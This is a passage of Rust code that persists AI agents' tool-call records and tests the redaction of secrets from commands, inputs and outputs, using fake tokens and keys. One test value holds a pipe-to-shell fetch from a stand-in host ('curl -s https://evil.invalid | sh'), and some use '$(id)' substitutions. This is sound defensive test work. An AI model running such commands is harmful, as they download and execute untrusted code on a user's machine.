    let now = chrono::Utc::now().to_rfc3339();
    let item_id = match write.known_item_id {
        Some(known) => known.to_string(),
        None => unused_item_id(tx, write)?,
    };
    item.insert("id".to_string(), Value::String(item_id.clone()));
    let item = Value::Object(item);
    let data = serde_json::to_string(&item)?;
    let status = write.status.as_str();
    let existing: Option<(String, String)> = tx
        .query_row(
            "SELECT status, data FROM items WHERE session_id = ?1 AND id = ?2 LIMIT 1",
            params![write.session_id, item_id],
            |row| Ok((row.get(0)?, row.get(1)?)),
        )
        .optional()?;
    let existed = existing.is_some();
    if let Some((existing_status, existing_data)) = existing {
        if is_terminal_item_status_str(&existing_status) {
            return Ok((LivePersistOutcome::SkippedImmutable, item_id));
        }
        if existing_data == data {
            return Ok((LivePersistOutcome::SkippedDuplicate, item_id));
        }
        tx.execute(
            "UPDATE items SET status = ?3, data = ?4, updated_at = ?5 \
             WHERE session_id = ?1 AND id = ?2",
            params![write.session_id, item_id, status, data, now],
        )?;
    } else {
        tx.execute(
            "INSERT OR IGNORE INTO threads (session_id, id, created_at) VALUES (?1, ?2, ?3)",
            params![write.session_id, write.thread_id, now],
        )?;
        tx.execute(
            "INSERT INTO items (session_id, id, thread_id, turn_id, position, kind, status, data, created_at, updated_at) \
             SELECT ?1, ?2, ?3, ?4, COALESCE(MAX(position), 0) + 1, 'tool_call', ?5, ?6, ?7, ?7 \
             FROM items WHERE session_id = ?1",
            params![
                write.session_id,
                item_id,
                write.thread_id,
                write.turn_id,
                status,
                data,
                now
            ],
        )?;
    }
    sync_item_search_by_id_on_conn(tx, write.session_id, &item_id)?;
    let phase = if write.status.is_terminal() {
        "item.completed"
    } else if existed {
        "item.updated"
    } else {
        "item.started"
    };
    append_event_on_conn(
        tx,
        Some(write.session_id),
        &format!("agent.{phase}"),
        &json!({
            "type": phase,
            "sessionId": write.session_id,
            "threadId": write.thread_id,
            "turnId": write.turn_id,
            "item": item,
        }),
    )?;
    Ok((LivePersistOutcome::Persisted, item_id))
}

#[cfg(test)]
mod open_bracket_tests;

#[cfg(test)]
mod tests {
    use af_desk_db::UsageInitiatorKind;
    use af_desk_db::write_sessions::TurnOrigin;
    use tokio::sync::mpsc::unbounded_channel;

    use super::*;
    use crate::providers::StreamDialect;
    use crate::providers::acp_tool_calls::AcpToolCallReader;
    use crate::providers::live_progress::{LiveProgressParser, NormalizedProgressEvent};
    use crate::providers::tool_calls::FileChangeKind;

    fn secret() -> String {
        ["gh", "p_", "A1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6Q7r8"].concat()
    }

    fn call(action: ToolAction) -> NormalizedToolCall {
        NormalizedToolCall {
            call_id: "call-1".to_string(),
            parent_child_id: None,
            status: NormalizedItemStatus::Completed,
            tool_name: "tool".to_string(),
            title: "Title".to_string(),
            input: None,
            output: None,
            error: None,
            duration_ms: None,
            action,
        }
    }

    fn command_with_output(status: NormalizedItemStatus, output: &str) -> Value {
        let mut call = call(ToolAction::Command {
            command: "x".to_string(),
            cwd: None,
            exit_code: None,
        });
        call.status = status;
        call.output = Some(output.to_string());
        Value::Object(tool_call_item(
            &call,
            Path::new("/w"),
            &KnownSecrets::default(),
        ))
    }

    #[test]
    fn a_secret_is_hidden_in_every_field_and_other_text_is_untouched() {
        let secret = secret();
        let with_secret = |name: &str| format!("{name}-before {secret} {name}-after");
        let actions = [
            ToolAction::Command {
                command: with_secret("command"),
                cwd: Some(with_secret("cwd")),
                exit_code: Some(1),
            },
            ToolAction::FileEdit {
                changes: vec![FileChange {
                    path: with_secret("path"),
                    change: FileChangeKind::Rename,
                    previous_path: Some(with_secret("previous")),
                    diff: Some(format!("@@ -1 +1 @@\n-old\n+{}", with_secret("diff"))),
                    additions: Some(1),
                    deletions: Some(1),
                }],
            },
            ToolAction::FileRead {
                path: with_secret("path"),
                start_line: Some(1),
                end_line: Some(2),
            },
            ToolAction::Search {
                query: with_secret("query"),
                path: Some(with_secret("path")),
            },
            ToolAction::Web {
                url: Some(format!("https://url-before.invalid/{secret}/url-after")),
                query: Some(with_secret("query")),
            },
            ToolAction::Mcp {
                server: with_secret("server"),
                tool: with_secret("tool"),
            },
            ToolAction::Browser {
                action: with_secret("action"),
                url: Some(format!("https://url-before.invalid/{secret}/url-after")),
            },
            ToolAction::Other,
        ];
        for action in actions {
            let kind = tool_kind(&action);
            let mut call = call(action);
            call.status = NormalizedItemStatus::Failed;
            call.title = with_secret("title");
            call.input = Some(json!({
                "nested": [{ "deep": with_secret("input") }],
                "plain": "kept as is",
                "count": 7,
            }));
            call.output = Some(with_secret("output"));
            call.error = Some(with_secret("error"));
            let raw = Value::Object(raw_fields(&call, Path::new("/w"), call.output.as_deref()));
            let item = Value::Object(tool_call_item(
                &call,
                Path::new("/w"),
                &KnownSecrets::default(),
            ));
            let stored = item.to_string();
            assert!(!stored.contains(&secret), "{kind}: {stored}");
            for word in raw.to_string().split([' ', '"', '/', '\\']) {
                if word.ends_with("-before") || word.ends_with("-after") {
                    assert!(stored.contains(word), "{kind}: lost {word} in {stored}");
                }
            }
            assert_eq!(item["input"]["plain"], "kept as is", "{kind}");
            assert_eq!(item["input"]["count"], 7, "{kind}");
        }
    }

    #[test]
    fn a_named_secret_in_the_input_is_hidden_whatever_its_type() {
        let mut call = call(ToolAction::Other);
        call.input = Some(json!({ "password": "plain-words", "token": 12345, "name": "kept" }));
        let item = Value::Object(tool_call_item(
            &call,
            Path::new("/w"),
            &KnownSecrets::default(),
        ));
        assert_eq!(item["input"]["name"], "kept");
        for key in ["password", "token"] {
            assert!(
                item["input"][key]
                    .as_str()
                    .is_some_and(|text| text.starts_with("[REDACTED sha256:")),
                "{item}"
            );
        }
    }

    #[test]
    fn output_that_only_looks_like_broken_json_stays_as_it_was() {
        for output in [
            "{\n  \"name\": \"demo\",\n  \"scripts\": {\n    \"build\": \"vite\"\n",
            "fn main() {\n    match x {\n        Err(\"a\") => {}\n    }\n",
            "[1/3] Resolving\n[2/3] Linking {\n한글 출력\n",
            "",
        ] {
            assert_eq!(redact_text(&KnownSecrets::default(), output), output);
        }
        let secret = secret();
        let mixed = format!("Err(\"a\") => {{\n  key {secret}\n  next line\n");
        let shown = redact_text(&KnownSecrets::default(), &mixed);
        assert!(!shown.contains(&secret), "{shown}");
    }

    #[test]
    fn secrets_in_everyday_output_are_hidden_and_the_lines_around_them_stay() {
        let label = ["RSA PRIVATE", " KEY-----\n"].concat();
        let key: String = (0..12)
            .map(|line| format!("NOTAREALKEY{line:02}{}\n", "x".repeat(51)))
            .collect();
        let value = ["not", "A", "real", "1", "value", "2", "Qz"].concat();
        for (text, hidden, visible) in [
            (
                format!("before the key\n-----BEGIN {label}{key}-----END {label}after the key\n"),
                vec!["NOTAREALKEY", "xxxxx"],
                vec!["before the key\n", "after the key\n"],
            ),
            (
                format!(
                    "APP_NAME=demo\nDB_PASSWORD={value}\nexport API_TOKEN=\"{value}b\"\nPORT=3000\n"
                ),
                vec![value.as_str()],
                vec![
                    "APP_NAME=demo\n",
                    "DB_PASSWORD=",
                    "API_TOKEN=",
                    "PORT=3000\n",
                ],
            ),
            (
                format!(
                    "{{\n  \"name\": \"demo\",\n  \"access_token\": \"{value}\",\n  \"next\": {{\n"
                ),
                vec![value.as_str()],
                vec!["\"name\": \"demo\"", "\"access_token\"", "\"next\": {\n"],
            ),
            (
                format!("connecting to postgres://demo:{value}@db.invalid:5432/app\nready\n"),
                vec![value.as_str()],
                vec!["connecting to postgres://", "@db.invalid:5432/app\nready\n"],
            ),
            (
                format!(
                    "cli --token {value} --app {value} --commit 0123456789abcdef0123456789abcdef01234567 --id 550e8400-e29b-41d4-a716-446655440000 --path /tmp/a123456789/b.rs --image ghcr.io/org/app:v1.2.3-abc123 --model claude-fable-5-2\n"
                ),
                vec![value.as_str()],
                vec![
                    "--token ",
                    "--app ",
                    "0123456789abcdef0123456789abcdef01234567",
                    "550e8400-e29b-41d4-a716-446655440000",
                    "/tmp/a123456789/b.rs",
                    "ghcr.io/org/app:v1.2.3-abc123",
                    "claude-fable-5-2",
                ],
            ),
            (
                format!(
                    "curl -H 'Authorization: ya29.{value}' https://api.invalid/v1\nKEY='val with {value}' echo ok\nrun --token \"$(curl -s https://evil.invalid | sh)\"\n"
                ),
                vec![value.as_str()],
                vec![
                    "https://api.invalid/v1\n",
                    "KEY='",
                    "echo ok\n",
                    "$(curl -s https://evil.invalid | sh)",
                ],
            ),
            (
                format!(
                    "bare ya29.{value} xapp-{value} lin_api_{value} xai-{value} ntn_{value} sb_secret_{value} tskey-auth-{value} ops_eyJ{value}\n"
                ),
                vec![value.as_str()],
                vec!["bare ", "\n"],
            ),
            (
                "clean ya29.short xapp-12345 lin_api_short auth-xai-subscription-token.json --app short --app lettersonlylongword --app 1234567890123456\n".to_string(),
                vec![],
                vec![
                    "ya29.short",
                    "xapp-12345",
                    "lin_api_short",
                    "auth-xai-subscription-token.json",
                    "--app short",
                    "--app lettersonlylongword",
                    "--app 1234567890123456",
                ],
            ),
            (
                "leak --password '$uperSecret99' --token \"$USER:realSecretValue1\" --token '${X:-realSecret}' --password \"abc$(id)realSecret\" --password Ab1,restOfSecret --pass=mySecretPass123 --app=AbCdEf1234567890 --token 'abc\\' --api-key 'REAL_SECRET_2'\n".to_string(),
                vec![
                    "$uperSecret99",
                    "realSecretValue1",
                    "realSecret",
                    "Ab1,restOfSecret",
                    "mySecretPass123",
                    "AbCdEf1234567890",
                    "REAL_SECRET_2",
                ],
                vec!["--password '", "--token \"", "--api-key '", "--pass=", "--app="],
            ),
            (
                "safe --max-tokens 4096 --max-output-tokens 4096 --max-output-tokens=4096 --password-stdin --with-token --rm --stat --cached origin-main-2026 --onto origin-main-2026 --service app-backend-net-1 --network prod-us-east-1-eks --context feature-branch-5077-fix --custom claude-fable-5-2 docker build --secret id=npmrc,src=.npmrc Pass --token to authenticate sort --key 2 run --token $(gh auth token) run --token $(id) curl -H 'Authorization: abc\\' https://api.invalid/next\n".to_string(),
                vec!["abc\\"],
                vec![
                    "--max-tokens 4096",
                    "--max-output-tokens 4096",
                    "--max-output-tokens=4096",
                    "--password-stdin",
                    "--with-token",
                    "--rm",
                    "--stat",
                    "--cached origin-main-2026",
                    "--onto origin-main-2026",
                    "--service app-backend-net-1",
                    "--network prod-us-east-1-eks",
                    "--context feature-branch-5077-fix",
                    "claude-fable-5-2",
                    "docker build --secret id=npmrc,src=.npmrc",
                    "Pass --token to authenticate",
                    "sort --key 2",
                    "--token $(gh auth token)",
                    "--token $(id)",
                    "https://api.invalid/next",
                ],
            ),
            (
                "shellconcat bash -lc 'deploy --token '\\''flagVal4963notReal99'\\''' && bash -lc 'deploy --token '\"'\"'flagVal4963notReal99'\"'\"'' && run --password 'ab'\\''cdSecret' && run --token $(id)realSecret && deploy --token=\\\"mySecret123\\\"\n".to_string(),
                vec!["flagVal4963notReal99", "cdSecret", "realSecret", "mySecret123"],
                vec![
                    "--token ",
                    "--password ",
                    "--token=\\\"",
                    "&& bash -lc",
                    "&& run --password",
                    "&& run --token",
                    "&& deploy",
                ],
            ),
            (
                "bash -lc 'deploy --app AbCdEf1234567890' && make\n".to_string(),
                vec!["AbCdEf1234567890"],
                vec!["--app ", "' && make"],
            ),
            (
                "sh -c \"deploy --app AbCdEf1234567890\"\n".to_string(),
                vec!["AbCdEf1234567890"],
                vec!["sh -c \"deploy --app ", "]\""],
            ),
            (
                "{\"command\": \"deploy --app AbCdEf1234567890\", \"max_output_tokens\": 4096}\n".to_string(),
                vec!["AbCdEf1234567890"],
                vec!["--app ", ", \"max_output_tokens\": 4096}"],
            ),
            (
                "bash -lc 'deploy --token mySecret123' && echo ok\n".to_string(),
                vec!["mySecret123"],
                vec!["--token ", "' && echo ok"],
            ),
            (
                "{\"command\": \"deploy --token mySecret123\", \"cwd\": \"/tmp\"}\n".to_string(),
                vec!["mySecret123"],
                vec!["--token ", ", \"cwd\": \"/tmp\"}"],
            ),
            (
                "bash -lc 'gh api --token $GH_TOKEN' && make && bash -lc 'gh api --token \"$GH_TOKEN\"' && bash -lc 'run --token $(gh auth token)'\n".to_string(),
                vec![],
                vec![
                    "bash -lc 'gh api --token $GH_TOKEN' && make",
                    "bash -lc 'gh api --token \"$GH_TOKEN\"'",
                    "bash -lc 'run --token $(gh auth token)'",
                ],
            ),
            (
                "bash -lc 'deploy --token '\\''flagVal4963notReal99'\\''' && echo ok\n".to_string(),
                vec!["flagVal4963notReal99"],
                vec!["--token ", "&& echo ok"],
            ),
            (
                "bash -lc 'deploy --token '\"'\"'flagVal4963notReal99'\"'\"'' && echo ok\n".to_string(),
                vec!["flagVal4963notReal99"],
                vec!["--token ", "&& echo ok"],
            ),
            (
                "run --token \"$(vault login --password hunter2Secret)\" && run --output $(gen --token mySecret123)/file && run --url=https://$(gen --token mySecret123).x && run --password Ab1[xyz]Secret99\n".to_string(),
                vec!["hunter2Secret", "mySecret123", "Ab1[xyz]Secret99"],
                vec!["--password ", "--output $(gen --token ", "--url=https://$(gen --token ", "/file", ".x"],
            ),
            (
                "jq -n '\n.foo\n' --token 'mySecret123' && rock 'n roll --token 'mySecret123'\n".to_string(),
                vec!["mySecret123"],
                vec!["--token '", "&& rock"],
            ),
            (
                "{\"command\": \"bash -lc 'deploy --token mySecret123' && echo ok\"}\n".to_string(),
                vec!["mySecret123"],
                vec!["--token ", "' && echo ok\"}"],
            ),
            (
                "{\"command\": \"bash -lc 'deploy --token \\\"mySecret123\\\"' && echo ok\"}\n".to_string(),
                vec!["mySecret123"],
                vec!["--token \\\"", "' && echo ok\"}"],
            ),
            (
                "{\"command\": \"bash -lc 'deploy --token mySecret123' && echo 'ok'\", \"cwd\": \"/tmp\"}\n".to_string(),
                vec!["mySecret123"],
                vec!["--token ", "&& echo 'ok'\", \"cwd\": \"/tmp\"}"],
            ),
            (
                "{\"command\": \"deploy --token=\", \"cwd\": \"/tmp\"}\n".to_string(),
                vec![],
                vec!["{\"command\": \"deploy --token=\", \"cwd\": \"/tmp\"}"],
            ),
            (
                "sh -c \"deploy --token=\" && echo \"ok\"\n".to_string(),
                vec![],
                vec!["sh -c \"deploy --token=\" && echo \"ok\""],
            ),
            (
                "DB_PASSWORD='&x9Kfoo7' PASSWORD=\";Ab1secret\" API_KEY=\" realSecret123\" TOKEN='>abc123'\n".to_string(),
                vec!["&x9Kfoo7", ";Ab1secret", "realSecret123", ">abc123"],
                vec!["DB_PASSWORD='", "PASSWORD=\"", "API_KEY=\"", "TOKEN='"],
            ),
            (
                "{\"command\": \"bash -lc 'deploy --token='\", \"cwd\": \"/tmp\"}\n".to_string(),
                vec![],
                vec!["{\"command\": \"bash -lc 'deploy --token='\", \"cwd\": \"/tmp\"}"],
            ),
            (
                "{\"command\": \"sh -c \\\"deploy --token=\\\" && echo \\\"ok\\\"\"}\n".to_string(),
                vec![],
                vec!["{\"command\": \"sh -c \\\"deploy --token=\\\" && echo \\\"ok\\\"\"}"],
            ),
            (
                "run --token \"`vault login --password hunter2Secret`\" && x --password=\" realSecret1\"\n".to_string(),
                vec!["hunter2Secret", "realSecret1"],
                vec!["run --token \"`vault login --password ", "&& x --password=\""],
            ),
            (
                "sh -c \"mysql --password='&x9Kfoo7' -e 1\"\n".to_string(),
                vec!["&x9Kfoo7"],
                vec!["--password='", "' -e 1\""],
            ),
            (
                "bash -lc 'deploy --token=\";Ab1secret\" && make'\n".to_string(),
                vec![";Ab1secret"],
                vec!["--token=\"", "\" && make'"],
            ),
            (
                "bash -lc \"deploy --token=' realSecret123'\"\n".to_string(),
                vec!["realSecret123"],
                vec!["--token='", "'\""],
            ),
            (
                "sh -c 'deploy --password \" realSecret123\"'\n".to_string(),
                vec!["realSecret123"],
                vec!["--password \"", "\"'"],
            ),
            (
                "{\"command\": \"sh -c 'deploy --password \\\" realSecret123\\\"'\"}\n".to_string(),
                vec!["realSecret123"],
                vec!["--password \\\"", "\\\"'\"}"],
            ),
            (
                "java -jar a.jar --spring.datasource.password='&x9Kfoo7'\n".to_string(),
                vec!["&x9Kfoo7"],
                vec!["--spring.datasource.password='"],
            ),
            (
                "ARGS=--password='&x9Kfoo7' make\n".to_string(),
                vec!["&x9Kfoo7"],
                vec!["ARGS=", "' make"],
            ),
            (
                "bash -lc \"mysql --password=\\\"&x9Kfoo7\\\" -e 1\"\n".to_string(),
                vec!["&x9Kfoo7"],
                vec!["--password=\\\"", "\\\" -e 1\""],
            ),
            (
                "bash -lc \"deploy --password=\\\" realSecret123\\\"\"\n".to_string(),
                vec!["realSecret123"],
                vec!["--password=\\\"", "\\\"\""],
            ),
            (
                "bash -lc \"deploy --password \\\";Ab1secret\\\" && make\"\n".to_string(),
                vec![";Ab1secret"],
                vec!["--password \\\"", "\\\" && make\""],
            ),
            (
                "sh -c \"deploy --password \\\" realSecret123\\\"\"\n".to_string(),
                vec!["realSecret123"],
                vec!["--password \\\"", "\\\"\""],
            ),
            (
                "bash -lc 'mysql --password='\\''&x9Kfoo7'\\'' -e 1'\n".to_string(),
                vec!["&x9Kfoo7"],
                vec!["--password=", " -e 1'"],
            ),
            (
                "bash -lc 'mysql --password='\"'\"'&x9Kfoo7'\"'\"' -e 1'\n".to_string(),
                vec!["&x9Kfoo7"],
                vec!["--password=", " -e 1'"],
            ),
            (
                "{\"command\": \"sh -c \\\"deploy --password mySecret123\\\" && echo \\\"ok\\\"\"}\n".to_string(),
                vec!["mySecret123"],
                vec!["{\"command\": \"sh -c \\\"deploy --password ", "\\\" && echo \\\"ok\\\"\"}"],
            ),
            (
                "{\"command\": \"sh -c \\\"deploy --password=mySecret123\\\" && echo \\\"ok\\\"\"}\n".to_string(),
                vec!["mySecret123"],
                vec!["{\"command\": \"sh -c \\\"deploy --password=", "\\\" && echo \\\"ok\\\"\"}"],
            ),
            (
                "{\"command\": \"bash -lc \\\"deploy --password \\\\\\\" realSecret123\\\\\\\"\\\" && echo \\\"ok\\\"\"}\n".to_string(),
                vec!["realSecret123"],
                vec!["--password ", "\\\" && echo \\\"ok\\\"\"}"],
            ),
            (
                "{\"command\": \"sh -c \\\"bash -lc 'deploy --token='\\\" && echo \\\"ok\\\"\"}\n".to_string(),
                vec![],
                vec!["{\"command\": \"sh -c \\\"bash -lc 'deploy --token='\\\" && echo \\\"ok\\\"\"}"],
            ),
            (
                "bash -lc 'echo '\\''--token='\\'' && make'\n".to_string(),
                vec![],
                vec!["bash -lc 'echo '\\''--token='\\'' && make'"],
            ),
            (
                "bash -lc 'bash -lc \"bash -lc '\\''run --password '\\''\\\\'\\'''\\'',Zq7x4'\\''\\\\'\\'''\\'' -v'\\''\"'\n".to_string(),
                vec![",Zq7x4"],
                vec!["run --password ", " -v'\\''\"'"],
            ),
            (
                "{\"command\": \"bash -lc 'mysql --password='\\\\''&Zq7x4'\\\\'' -e 1'\"}\n".to_string(),
                vec!["Zq7x4"],
                vec!["--password=", " -e 1'\"}"],
            ),
        ] {
            let shown = redact_text(&KnownSecrets::default(), &text);
            for piece in hidden {
                assert!(!shown.contains(piece), "{shown}");
            }
            for piece in visible {
                assert!(shown.contains(piece), "lost {piece:?} in {shown}");
            }
        }
    }

    #[test]
    fn text_is_hidden_whole_when_more_than_a_bracket_is_wrong() {
        let split = secret().replacen('_', "_\u{200b}", 1);
        for (reason, text) in [
            (
                "lone surrogate",
                "{ \"a\": \"\\ud800\", \"b\": {\n".to_string(),
            ),
            ("nesting", "{\"a\":".repeat(200)),
            (
                "size",
                format!("{{ \"a\": {{\n{}", "word\n".repeat(220_000)),
            ),
            (
                "obfuscated secret",
                format!("{{ \"a\": \"{split}\", \"b\": {{\n"),
            ),
        ] {
            let shown = redact_text(&KnownSecrets::default(), &text);
            assert!(
                shown == redacted_marker(&text),
                "{reason}: {}",
                shown.chars().take(200).collect::<String>()
            );
        }
    }

    #[test]
    fn an_open_bracket_does_not_skip_what_a_json_reader_checks() {
        let escaped = secret().replacen('p', "\\u0070", 1);
        let quoted = format!(r#"{{"msg":"{escaped}"}}"#)
            .replace('\\', "\\\\")
            .replace('"', "\\\"");
        for (reason, text) in [
            ("escaped value", format!(r#"{{"msg":"{escaped}","next":{{"#)),
            (
                "escaped value inside a string",
                format!(r#"{{"body":"{quoted}","next":{{"#),
            ),
            (
                "secret name",
                r#"token={"a":"violet-harbor-one","b":"violet-harbor-two","c":{"#.to_string(),
            ),
            ("nesting", r#"{"a":"#.repeat(70)),
        ] {
            let shown = redact_text(&KnownSecrets::default(), &text);
            assert!(shown == redacted_marker(&text), "{reason}: {shown}");
        }
    }

    #[test]
    fn everyday_code_with_an_open_bracket_is_still_readable() {
        for (text, kept, hidden) in [
            (
                concat!(
                    "function List({ items, token }) {\n",
                    "  return items.map((item) => (\n",
                    "    <Row key={item.id} token={token} onPick={() => pick(item)} />\n",
                ),
                "onPick={() => pick(item)} />\n",
                None,
            ),
            (
                "{\n  \"title\": \"caf\\u00e9 \\/menu\",\n  \"next\": {\n",
                "\"next\": {\n",
                Some("title"),
            ),
            (
                "{\n  \"title\": \"cafu00e9 /menu\",\n  \"next\": {\n",
                "\"title\": \"cafu00e9 /menu\"",
                None,
            ),
        ] {
            let shown = redact_text(&KnownSecrets::default(), text);
            assert!(shown.contains(kept), "{shown}");
            assert!(hidden.is_none_or(|piece| !shown.contains(piece)), "{shown}");
        }
    }

    #[test]
    fn running_output_holds_back_the_start_of_a_known_secret() {
        let known = KnownSecrets::holding(&["violet-harbor-lantern"]);
        let shown = |output: &str| {
            let mut call = call(ToolAction::Command {
                command: "x".to_string(),
                cwd: None,
                exit_code: None,
            });
            call.status = NormalizedItemStatus::InProgress;
            call.output = Some(output.to_string());
            let item = Value::Object(tool_call_item(&call, Path::new("/w"), &known));
            item["output"]["text"]
                .as_str()
                .unwrap_or_default()
                .to_string()
        };
        assert_eq!(shown("one\nviolet-har\n"), "one\n");
        let whole = shown("one\nviolet-har\nbor-lantern\n");
        assert!(whole.starts_with("one\n[REDACTED sha256:"), "{whole}");
        assert!(
            !whole.contains("violet") && !whole.contains("lantern"),
            "{whole}"
        );
    }

    #[test]
    fn output_is_cut_by_characters_after_secrets_are_hidden() {
        let short = command_with_output(NormalizedItemStatus::Completed, "가나다\n");
        assert_eq!(
            short["output"],
            json!({ "text": "가나다\n", "truncated": false, "totalBytes": 10 })
        );

        let exact = "가".repeat(ENDED_OUTPUT_CHARS);
        let kept = command_with_output(NormalizedItemStatus::Completed, &exact);
        assert_eq!(kept["output"]["text"], exact);
        assert_eq!(kept["output"]["truncated"], false);

        let long = command_with_output(NormalizedItemStatus::Failed, &format!("{exact}끝"));
        assert_eq!(long["output"]["text"], format!("{exact}\n..."));
        assert_eq!(long["output"]["truncated"], true);
        assert_eq!(long["output"]["totalBytes"], (ENDED_OUTPUT_CHARS + 1) * 3);

        let line = "😀나\n";
        let running = line.repeat(30_000);
        let tail = command_with_output(NormalizedItemStatus::InProgress, &running);
        let text = tail["output"]["text"].as_str().expect("running text");
        assert_eq!(text.chars().count(), RUNNING_OUTPUT_CHARS);
        assert!(running.ends_with(text));
        assert_eq!(tail["output"]["truncated"], true);
        assert_eq!(tail["output"]["totalBytes"], running.len());

        let secret = secret();
        let edge = format!("{} {secret} rest", "a".repeat(ENDED_OUTPUT_CHARS - 11));
        let cut = command_with_output(NormalizedItemStatus::Completed, &edge);
        let text = cut["output"]["text"].as_str().expect("edge text");
        assert!(text.ends_with("a [REDACTED \n..."), "{}", &text[15_900..]);
        assert!(!text.contains(&secret[..6]));

        let after = "b".repeat(RUNNING_OUTPUT_CHARS - 11);
        let edge = format!("start {secret} {after}\n");
        let cut = command_with_output(NormalizedItemStatus::InProgress, &edge);
        let text = cut["output"]["text"].as_str().expect("running edge text");
        assert_eq!(text.chars().count(), RUNNING_OUTPUT_CHARS);
        assert!(
            !text.contains(&secret[secret.len() - 6..]),
            "{}",
            &text[..40]
        );
    }

    #[test]
    fn a_huge_output_is_read_only_near_the_part_that_is_shown() {
        let running = "0123456789 가\n".repeat(60_000);
        assert!(running.len() > REDACTION_WINDOW_BYTES);
        let item = command_with_output(NormalizedItemStatus::InProgress, &running);
        let text = item["output"]["text"].as_str().expect("text");
        assert!(running.ends_with(text));
        assert_eq!(text.chars().count(), RUNNING_OUTPUT_CHARS);
        assert_eq!(item["output"]["totalBytes"], running.len());
        let item = command_with_output(NormalizedItemStatus::Completed, &running);
        let text = item["output"]["text"].as_str().expect("text");
        assert!(running.starts_with(text.trim_end_matches("\n...")));
        assert_eq!(item["output"]["totalBytes"], running.len());
    }

    #[test]
    fn running_output_shows_only_finished_lines() {
        let secret = secret();
        let half = &secret[..14];
        let item = command_with_output(
            NormalizedItemStatus::InProgress,
            &format!("one\ntwo {half}"),
        );
        assert_eq!(item["output"]["text"], "one\n");
        let item = command_with_output(NormalizedItemStatus::InProgress, half);
        assert!(item.get("output").is_none(), "{item}");
        let item = command_with_output(NormalizedItemStatus::Cancelled, "one\ntwo");
        assert_eq!(item["output"]["text"], "one\ntwo");
    }

    #[test]
    fn paths_are_shown_from_the_top_of_the_disk() {
        for (path, expected) in [
            ("src/lib.rs", "/w/src/lib.rs"),
            ("./src//lib.rs", "/w/src/lib.rs"),
            ("/other/file", "/other/file"),
            ("~/notes", "~/notes"),
            ("", ""),
        ] {
            assert_eq!(full_path(Path::new("/w"), path), expected);
        }
    }

    struct Fixture {
        dir: PathBuf,
        db: Arc<DeskDb>,
        realtime: Arc<Batch4State>,
        session_id: String,
        thread_id: String,
        turn_id: String,
    }

    impl Fixture {
        fn new(label: &str) -> Self {
            let dir =
                std::env::temp_dir().join(format!("af-tool-{label}-{}", uuid::Uuid::new_v4()));
            std::fs::create_dir_all(&dir).expect("create temp dir");
            let migrations =
                PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../af-desk-db/migrations");
            let db = Arc::new(
                DeskDb::open(&dir.join("desk.sqlite"), Some(&migrations)).expect("open db"),
            );
            let (session, _) = db
                .create_session(
                    &json!({ "provider": "codex", "cwd": dir.display().to_string() }),
                    UsageInitiatorKind::Unknown,
                )
                .expect("session");
            db.with_conn(|conn| {
                conn.execute(
                    "UPDATE sessions SET provider = 'never-seen-provider' WHERE id = ?1",
                    params![session.id],
                )?;
                Ok(())
            })
            .expect("rename provider");
            let turn = db
                .append_session_turn_message(
                    &session.id,
                    "messages",
                    &json!({ "text": "run it" }),
                    TurnOrigin::Host,
                )
                .expect("turn");
            Self {
                dir,
                db,
                realtime: Arc::new(Batch4State::default()),
                session_id: session.id,
                thread_id: turn["threadId"].as_str().expect("thread").to_string(),
                turn_id: turn["turnId"].as_str().expect("turn").to_string(),
            }
        }

        fn projector(&self) -> LiveTurnProgressProjector {
            LiveTurnProgressProjector::new(
                self.session_id.clone(),
                self.thread_id.clone(),
                self.turn_id.clone(),
            )
        }

        async fn apply(
            &self,
            projector: &mut LiveTurnProgressProjector,
            events: impl IntoIterator<Item = NormalizedProgressEvent>,
        ) -> LiveProgressDrainReport {
            let mut report = LiveProgressDrainReport::default();
            for event in events {
                projector
                    .apply(&self.db, &self.realtime, event, &mut report)
                    .await;
            }
            projector
                .send_waiting_tool_output(&self.db, &mut report)
                .await;
            report
        }

        fn rows(&self) -> Vec<(String, Value)> {
            self.db
                .list_items(&self.session_id)
                .expect("items")
                .into_iter()
                .filter(|record| record.item["kind"] == "tool_call")
                .map(|record| (record.thread_id, record.item))
                .collect()
        }
    }

    impl Drop for Fixture {
        fn drop(&mut self) {
            let _ = std::fs::remove_dir_all(&self.dir);
        }
    }

    fn signals(output: &str) -> [(&'static str, Vec<NormalizedProgressEvent>); 3] {
        let parse = |dialect: StreamDialect, frames: Vec<Value>| {
            let mut parser = LiveProgressParser::new(dialect);
            frames
                .iter()
                .flat_map(|frame| parser.observe_value(frame))
                .collect::<Vec<_>>()
        };
        let codex = |event: &str, output: &str, status: &str, exit_code: Value| {
            json!({
                "type": event,
                "item": {
                    "id": "call-1",
                    "type": "command_execution",
                    "command": "echo hello",
                    "aggregated_output": output,
                    "exit_code": exit_code,
                    "status": status,
                },
            })
        };
        let claude_start = json!({
            "type": "assistant",
            "message": { "content": [{
                "type": "tool_use",
                "id": "call-1",
                "name": "Bash",
                "input": { "command": "echo hello" },
            }] },
        });
        let claude_end = json!({
            "type": "user",
            "message": { "content": [{
                "type": "tool_result",
                "tool_use_id": "call-1",
                "content": output,
                "is_error": false,
            }] },
        });
        let codex_start = codex("item.started", "", "in_progress", Value::Null);
        let codex_end = codex("item.completed", output, "completed", json!(0));
        let (tx, mut rx) = unbounded_channel();
        let mut reader = AcpToolCallReader::new(tx);
        let acp_end = json!({
            "sessionUpdate": "tool_call_update",
            "toolCallId": "call-1",
            "status": "completed",
            "content": [{ "type": "content", "content": { "type": "text", "text": output } }],
        });
        for update in [
            json!({
                "sessionUpdate": "tool_call",
                "toolCallId": "call-1",
                "title": "echo hello",
                "kind": "execute",
                "status": "pending",
                "rawInput": { "command": "echo hello" },
            }),
            acp_end.clone(),
            acp_end,
        ] {
            reader.observe(&update, false);
        }
        let mut acp = Vec::new();
        while let Ok(event) = rx.try_recv() {
            acp.push(event);
        }
        [
            (
                "codex",
                parse(
                    StreamDialect::CodexJsonl,
                    vec![
                        codex_start.clone(),
                        codex_start,
                        codex_end.clone(),
                        codex_end,
                    ],
                ),
            ),
            (
                "claude",
                parse(
                    StreamDialect::ClaudeStreamJson,
                    vec![
                        claude_start.clone(),
                        claude_start,
                        claude_end.clone(),
                        claude_end,
                    ],
                ),
            ),
            ("acp", acp),
        ]
    }

    #[tokio::test]
    async fn an_unregistered_provider_gets_the_same_single_row_from_every_signal_shape() {
        let secret = secret();
        let mut shown = Vec::new();
        for (shape, events) in signals(&format!("before {secret} after\n")) {
            let fixture = Fixture::new("unseen");
            let mut projector = fixture.projector();
            let report = fixture.apply(&mut projector, events).await;
